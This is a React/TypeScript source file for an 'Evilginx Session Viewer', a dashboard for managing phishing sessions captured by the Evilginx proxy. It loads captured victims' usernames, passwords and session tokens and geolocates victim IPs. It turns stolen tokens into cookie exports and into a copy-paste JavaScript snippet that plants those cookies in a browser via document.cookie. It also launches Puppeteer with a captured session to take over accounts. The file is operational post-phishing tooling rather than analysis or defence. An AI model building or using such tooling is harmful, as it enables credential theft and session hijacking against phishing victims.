"use client"

import type React from "react"
import { useState, useCallback, useEffect } from "react"
import { Card, CardContent, CardHeader, CardTitle } from "@/components/ui/card"
import { SessionControls } from "@/components/session-controls"
import { SessionStats } from "@/components/session-stats"
import { SessionList } from "@/components/session-list"

// ... (interfaces remain the same)
interface SessionData {
  id?: string
  session_id?: string
  username?: string
  password?: string
  remote_addr?: string
  phishlet?: string
  landing_url?: string
  useragent?: string
  create_time?: number
  update_time?: number
  tokens?: Record<string, any>
  custom?: Record<string, any>
}

interface GeoInfo {
  country: string
  countryCode: string
  flag: string
}

const deduplicateSessions = (sessions: SessionData[]): SessionData[] => {
  const map = new Map<string, SessionData>()
  sessions.forEach((s) => {
    const key = s.session_id || s.id || ""
    if (!key) return
    const existing = map.get(key)
    if (!existing || (s.update_time || 0) > (existing.update_time || 0)) {
      map.set(key, s)
    }
  })
  return Array.from(map.values())
}


export default function EvilginxViewer() {
  const [sessions, setSessions] = useState<SessionData[]>([])
  const [filteredSessions, setFilteredSessions] = useState<SessionData[]>([])
  const [geoCache, setGeoCache] = useState<Map<string, GeoInfo>>(new Map())
  const [searchQuery, setSearchQuery] = useState("")
  const [filterCredentials, setFilterCredentials] = useState(false)
  const [filterCookies, setFilterCookies] = useState(false)
  const [expandedSessions, setExpandedSessions] = useState<Set<string>>(new Set())
  const [isLoading, setIsLoading] = useState(false)
  const [isBackendLoading, setIsBackendLoading] = useState(true);

  // ... (parseRedisData and getCountryFlag functions remain the same)
  const parseRedisData = useCallback((content: string): SessionData[] => {
    try {
      const sessions: SessionData[] = []
      const lines = content.split("\n")

      for (let i = 0; i < lines.length; i++) {
        const line = lines[i].trim()

        if (line.includes("sessions:") && i + 1 < lines.length) {
          try {
            let jsonLine = ""
            for (let j = i + 1; j < lines.length && j < i + 10; j++) {
              const nextLine = lines[j].trim()
              if (nextLine.startsWith("{") && nextLine.endsWith("}")) {
                jsonLine = nextLine
                break
              }
            }

            if (jsonLine) {
              const sessionData = JSON.parse(jsonLine)
              sessions.push(sessionData)
            }
          } catch (e) {
            console.warn("Failed to parse session data:", e)
          }
        }
      }

      return sessions
    } catch (error) {
      console.error("Error parsing data:", error)
      return []
    }
  }, [])

  const getCountryFlag = useCallback((countryCode: string): string => {
    if (!countryCode) return "🌍"
    return countryCode.toUpperCase().replace(/./g, (char) => String.fromCodePoint(127397 + char.charCodeAt(0)))
  }, [])


  const lookupGeolocations = useCallback(
    async (sessionData: SessionData[]) => {
      const uniqueIPs = [...new Set(sessionData.map((s) => s.remote_addr).filter(Boolean))] as string[]
      const newGeoCache = new Map(geoCache)
      for (const ip of uniqueIPs) {
        if (!newGeoCache.has(ip)) {
          try {
            const response = await fetch(`https://ipapi.co/${ip}/json/`)
            const data = await response.json()
            newGeoCache.set(ip, {
              country: data.country_name || "Unknown",
              countryCode: data.country_code || "",
              flag: getCountryFlag(data.country_code),
            })
          } catch (error) {
            newGeoCache.set(ip, { country: "Unknown", countryCode: "", flag: "🌍" })
          }
        }
      }
      setGeoCache(newGeoCache)
    },
    [geoCache, getCountryFlag],
  )
    
  // ==> FIX: Removed lookupGeolocations from dependency array to prevent extra calls
  useEffect(() => {
    const fetchSessions = async () => {
      setIsBackendLoading(true);
      try {
        const response = await fetch('/api/sessions');
        if (!response.ok) throw new Error("Failed to fetch");
        const data = await response.json();
        if (data && data.length > 0) {
          const deduplicated = deduplicateSessions(data);
          setSessions(deduplicated);
          // setFilteredSessions will be updated by applyFilters
          lookupGeolocations(deduplicated);
        }
      } catch (error) {
        console.error('Failed to fetch sessions from backend:', error);
      } finally {
        setIsBackendLoading(false);
      }
    };
    fetchSessions();
  }, []); // Empty dependency array ensures this runs only once on mount


  // ... (handleFileLoad and other functions remain the same)
  const handleFileLoad = useCallback(
    async (event: React.ChangeEvent<HTMLInputElement>) => {
      const files = Array.from(event.target.files || [])
      if (files.length === 0) return

      setIsLoading(true)
      let allSessions: SessionData[] = []

      for (const file of files) {
        const content = await file.text()
        const sessionData = parseRedisData(content)
        allSessions = allSessions.concat(sessionData)
      }

      const deduplicated = deduplicateSessions(allSessions)
      setSessions(deduplicated)
      // setFilteredSessions will be updated by applyFilters
      setIsLoading(false)
      
      // ==> NEW: Save the loaded sessions to the backend
      try {
        await fetch('/api/sessions', {
          method: 'POST',
          headers: { 'Content-Type': 'application/json' },
          body: JSON.stringify(deduplicated),
        });
      } catch (error) {
        console.error('Failed to save sessions to backend:', error);
      }

      event.target.value = ""
      lookupGeolocations(deduplicated)
    },
    [parseRedisData, lookupGeolocations],
  )
  
  const clearAllSessions = useCallback(async () => {
    if (confirm("Are you sure you want to delete all stored session data? This cannot be undone.")) {
        try {
            await fetch('/api/sessions', { method: 'DELETE' });
            setSessions([]);
            setFilteredSessions([]);
            setGeoCache(new Map());
        } catch (error) {
            console.error('Failed to clear sessions:', error);
        }
    }
  }, []);

  const applyFilters = useCallback(() => {
    const filtered = sessions.filter((session) => {
      // Filter by credentials
      if (filterCredentials && !(session.username && session.password)) {
        return false
      }

      // Filter by cookies/tokens
      if (filterCookies && !(session.tokens && Object.keys(session.tokens).length > 0)) {
        return false
      }

      // Filter by search query
      if (searchQuery) {
        const searchableText = [
          session.username,
          session.password,
          session.remote_addr,
          session.phishlet,
          session.landing_url,
          session.useragent,
          session.session_id,
          session.id,
        ]
          .join(" ")
          .toLowerCase()

        if (!searchableText.includes(searchQuery.toLowerCase())) {
          return false
        }
      }

      return true
    })

    setFilteredSessions(filtered)
  }, [sessions, filterCredentials, filterCookies, searchQuery])

  useEffect(() => {
    applyFilters()
  }, [applyFilters])

  const copyToClipboard = useCallback(async (text: string, buttonId: string) => {
    try {
      await navigator.clipboard.writeText(text)

      // Update button state
      const button = document.getElementById(buttonId)
      if (button) {
        const originalText = button.textContent
        button.textContent = "Copied!"
        button.className = button.className + " bg-green-500"

        setTimeout(() => {
          button.textContent = originalText
          button.className = button.className.replace(" bg-green-500", "")
        }, 2000)
      }
    } catch (err) {
      console.error("Failed to copy text: ", err)
    }
  }, [])


  const exportData = useCallback(() => {
    const dataStr = JSON.stringify(filteredSessions, null, 2)
    const dataBlob = new Blob([dataStr], { type: "application/json" })
    const url = URL.createObjectURL(dataBlob)
    const link = document.createElement("a")
    link.href = url
    link.download = `evilginx-sessions-${new Date().toISOString().split("T")[0]}.json`
    link.click()
    URL.revokeObjectURL(url)
  }, [filteredSessions])

  const toggleSession = useCallback((sessionId: string) => {
    setExpandedSessions((prev) => {
      const newSet = new Set(prev)
      if (newSet.has(sessionId)) {
        newSet.delete(sessionId)
      } else {
        newSet.add(sessionId)
      }
      return newSet
    })
  }, [])
  const launchBrowser = useCallback(async (sessionId: string) => {
    const sessionToLaunch = sessions.find(s => (s.id || s.session_id) === sessionId);

    if (!sessionToLaunch) {
      console.error("Could not find session to launch.");
      // Here you could add a user-facing notification
      return;
    }

    try {
      await fetch('/api/puppeteer/launch', {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({ session: sessionToLaunch }),
      });
    } catch (error) {
      console.error('Failed to launch browser:', error);
    }
  }, [sessions]); // Add `sessions` as a dependency

  const buildSessionCookies = (session: SessionData) => {
    const cookies: any[] = []
    const expirationDate = 1790266200

    if (session.tokens && Object.keys(session.tokens).length > 0) {
      Object.entries(session.tokens).forEach(([domainKey, domainTokens]) => {
        if (typeof domainTokens === "object" && domainTokens !== null) {
          Object.entries(domainTokens).forEach(([tokenName, tokenObj]) => {
            const t = tokenObj as {
              Path?: string
              Value?: string
              Name?: string
              HttpOnly?: boolean
              HostOnly?: boolean
              Secure?: boolean
              SameSite?: number | string
            }
            cookies.push({
              path: t.Path || "/",
              domain: domainKey.startsWith(".") ? domainKey.substring(1) : domainKey,
              expirationDate,
              value: t.Value,
              name: t.Name,
              httpOnly: !!t.HttpOnly,
              hostOnly: !!t.HostOnly,
              secure: !!t.Secure,
              sameSite: t.SameSite === 4 ? "no_restriction" : t.SameSite,
            })
          })
        }
      })
    }

    return cookies
  }

  const buildCookieText = (cookies: any[]) =>
    cookies
      .map((cookie) => {
        const parts = [
          `${cookie.name}=${cookie.value}`,
          `Domain=${cookie.domain}`,
          `Path=${cookie.path}`,
          cookie.secure ? "Secure" : null,
          cookie.httpOnly ? "HttpOnly" : null,
          `SameSite=${cookie.sameSite}`,
          cookie.expirationDate ? `Expires=${new Date(cookie.expirationDate * 1000).toUTCString()}` : null,
        ].filter(Boolean)
        return parts.join("; ")
      })
      .join("\n")

  const downloadFile = (filename: string, content: string, mimeType = "text/plain") => {
    const blob = new Blob([content], { type: mimeType })
    const url = URL.createObjectURL(blob)
    const link = document.createElement("a")
    link.href = url
    link.download = filename
    link.click()
    URL.revokeObjectURL(url)
  }

  const copySingleSessionCookiesAsJson = useCallback(
    (session: SessionData) => {
      const cookies = buildSessionCookies(session)
      const sessionId = session.id || session.session_id || "session"
      copyToClipboard(JSON.stringify(cookies), `copy-cookies-json-${sessionId}`)
    },
    [copyToClipboard],
  )

  const copySingleSessionCookiesAsText = useCallback(
    (session: SessionData) => {
      const cookies = buildSessionCookies(session)
      const textOutput = buildCookieText(cookies)
      const sessionId = session.id || session.session_id || "session"
      copyToClipboard(textOutput, `copy-cookies-text-${sessionId}`)
    },
    [copyToClipboard],
  )

  const downloadSingleSessionCookiesAsJson = useCallback(
    (session: SessionData) => {
      const cookies = buildSessionCookies(session)
      const sessionId = session.id || session.session_id || "session"
      downloadFile(`${sessionId}-cookies.json`, JSON.stringify(cookies, null, 2), "application/json")
    },
    [],
  )

  const downloadSingleSessionCookiesAsText = useCallback(
    (session: SessionData) => {
      const cookies = buildSessionCookies(session)
      const sessionId = session.id || session.session_id || "session"
      downloadFile(`${sessionId}-cookies.txt`, buildCookieText(cookies), "text/plain")
    },
    [],
  )

  const copySingleSessionCookiesAsScript = useCallback(
    (session: SessionData) => {
      let script = ""
      const cookies: any[] = [];
      const expirationDate = 1790266200;

      if (session.tokens && Object.keys(session.tokens).length > 0) {
        Object.entries(session.tokens).forEach(([domainKey, domainTokens]) => {
          if (typeof domainTokens === "object" && domainTokens !== null) {
            Object.entries(domainTokens).forEach(([tokenName, tokenObj]) => {
              const t = tokenObj as {
                Path?: string;
                Value?: string;
                Name?: string;
                HttpOnly?: boolean;
                HostOnly?: boolean;
                Secure?: boolean;
                SameSite?: number | string;
              };
              cookies.push({
                path: t.Path || "/",
                domain: domainKey.startsWith(".") ? domainKey.substring(1) : domainKey,
                expirationDate,
                value: t.Value,
                name: t.Name,
                httpOnly: !!t.HttpOnly,
                hostOnly: !!t.HostOnly,
                secure: !!t.Secure,
                sameSite: t.SameSite === 4 ? "no_restriction" : t.SameSite
              });
            });
          }
        });
      }
      script = "(() => {let cookies = " + JSON.stringify(cookies) + "; function setCookie(key, value, domain, expires, path, isSecure = null) { domain = domain ? domain : window.location.hostname; if (key.startsWith('__Host')) { console.log('!important not set domain or browser will rejected due to setting a domain=>', key, value); document.cookie = `${key}=${value};${expires};path=${path};Secure;SameSite=None`; } else if (key.startsWith('__Secure')) { console.log('!important set secure flag or browser will rejected due to missing Secure directive=>', key, value); document.cookie = `${key}=${value};${expires};domain=${domain};path=${path};Secure;SameSite=None`; } else { if (isSecure) { if (window.location.hostname == domain) { document.cookie = `${key}=${value};${expires};path=${path};Secure;SameSite=None`; } else { document.cookie = `${key}=${value};${expires};domain=${domain};path=${path};Secure;SameSite=None`; } } else { console.log('Standard cookies Set', key, value); if (window.location.hostname == domain) { document.cookie = `${key}=${value};${expires};path=${path}`; } else { document.cookie = `${key}=${value};${expires};domain=${domain};path=${path}`; } } } } for (let cookie of cookies) { setCookie(cookie.name, cookie.value, cookie.domain, cookie.expires, cookie.path, cookie.secure); }})()";
      const sessionId = session.id || session.session_id || "session"
      copyToClipboard(script, `copy-cookies-script-${sessionId}`)
    },
    [copyToClipboard],
  )

  const downloadSingleSessionCookiesAsScript = useCallback(
    (session: SessionData) => {
      const cookies = buildSessionCookies(session)
      const sessionId = session.id || session.session_id || "session"
      const script =
        "(() => {let cookies = " +
        JSON.stringify(cookies) +
        "; function setCookie(key, value, domain, expires, path, isSecure = null) { domain = domain ? domain : window.location.hostname; if (key.startsWith('__Host')) { console.log('!important not set domain or browser will rejected due to setting a domain=>', key, value); document.cookie = `${key}=${value};${expires};path=${path};Secure;SameSite=None`; } else if (key.startsWith('__Secure')) { console.log('!important set secure flag or browser will rejected due to missing Secure directive=>', key, value); document.cookie = `${key}=${value};${expires};domain=${domain};path=${path};Secure;SameSite=None`; } else { if (isSecure) { if (window.location.hostname == domain) { document.cookie = `${key}=${value};${expires};path=${path};Secure;SameSite=None`; } else { document.cookie = `${key}=${value};${expires};domain=${domain};path=${path};Secure;SameSite=None`; } } else { console.log('Standard cookies Set', key, value); if (window.location.hostname == domain) { document.cookie = `${key}=${value};${expires};path=${path}`; } else { document.cookie = `${key}=${value};${expires};domain=${domain};path=${path}`; } } } } for (let cookie of cookies) { setCookie(cookie.name, cookie.value, cookie.domain, cookie.expires, cookie.path, cookie.secure); }})()"
      downloadFile(`${sessionId}-cookies.js`, script, "application/javascript")
    },
    [],
  )


  const stats = {
    total: sessions.length,
    withCredentials: sessions.filter((s) => s.username && s.password).length,
    uniqueIPs: new Set(sessions.map((s) => s.remote_addr)).size,
    uniquePhishlets: new Set(sessions.map((s) => s.phishlet)).size,
  }

  return (
    <div className="min-h-screen bg-gray-50 p-4">
      <div className="max-w-7xl mx-auto space-y-6">
        {/* ... (Header and Controls sections are the same, but with Checkbox fix) */}
        
        <Card>
          <CardHeader>
            <CardTitle className="text-2xl font-bold text-gray-900">Evilginx Session Viewer</CardTitle>
            <p className="text-gray-600">
              Analyze and manage phishing sessions with Puppeteer integration.
            </p>
          </CardHeader>
        </Card>

        <SessionControls
          onFileLoad={handleFileLoad}
          filterCredentials={filterCredentials}
          setFilterCredentials={setFilterCredentials}
          filterCookies={filterCookies}
          setFilterCookies={setFilterCookies}
          searchQuery={searchQuery}
          setSearchQuery={setSearchQuery}
          onExport={exportData}
          onClear={clearAllSessions}
          sessionsLength={sessions.length}
          filteredLength={filteredSessions.length}
        />

        {/* ... (Rest of the component remains the same) */}

        <SessionStats
          stats={stats}
          filterCredentials={filterCredentials}
          setFilterCredentials={setFilterCredentials}
        />

        <SessionList
          isBackendLoading={isBackendLoading}
          isLoading={isLoading}
          sessions={sessions}
          filteredSessions={filteredSessions}
          expandedSessions={expandedSessions}
          toggleSession={toggleSession}
          geoCache={geoCache}
          copyToClipboard={copyToClipboard}
          launchBrowser={launchBrowser}
          copySingleSessionCookiesAsJson={copySingleSessionCookiesAsJson}
          copySingleSessionCookiesAsText={copySingleSessionCookiesAsText}
          copySingleSessionCookiesAsScript={copySingleSessionCookiesAsScript}
          downloadSingleSessionCookiesAsJson={downloadSingleSessionCookiesAsJson}
          downloadSingleSessionCookiesAsText={downloadSingleSessionCookiesAsText}
          downloadSingleSessionCookiesAsScript={downloadSingleSessionCookiesAsScript}
        />
      </div>
    </div>
  )
}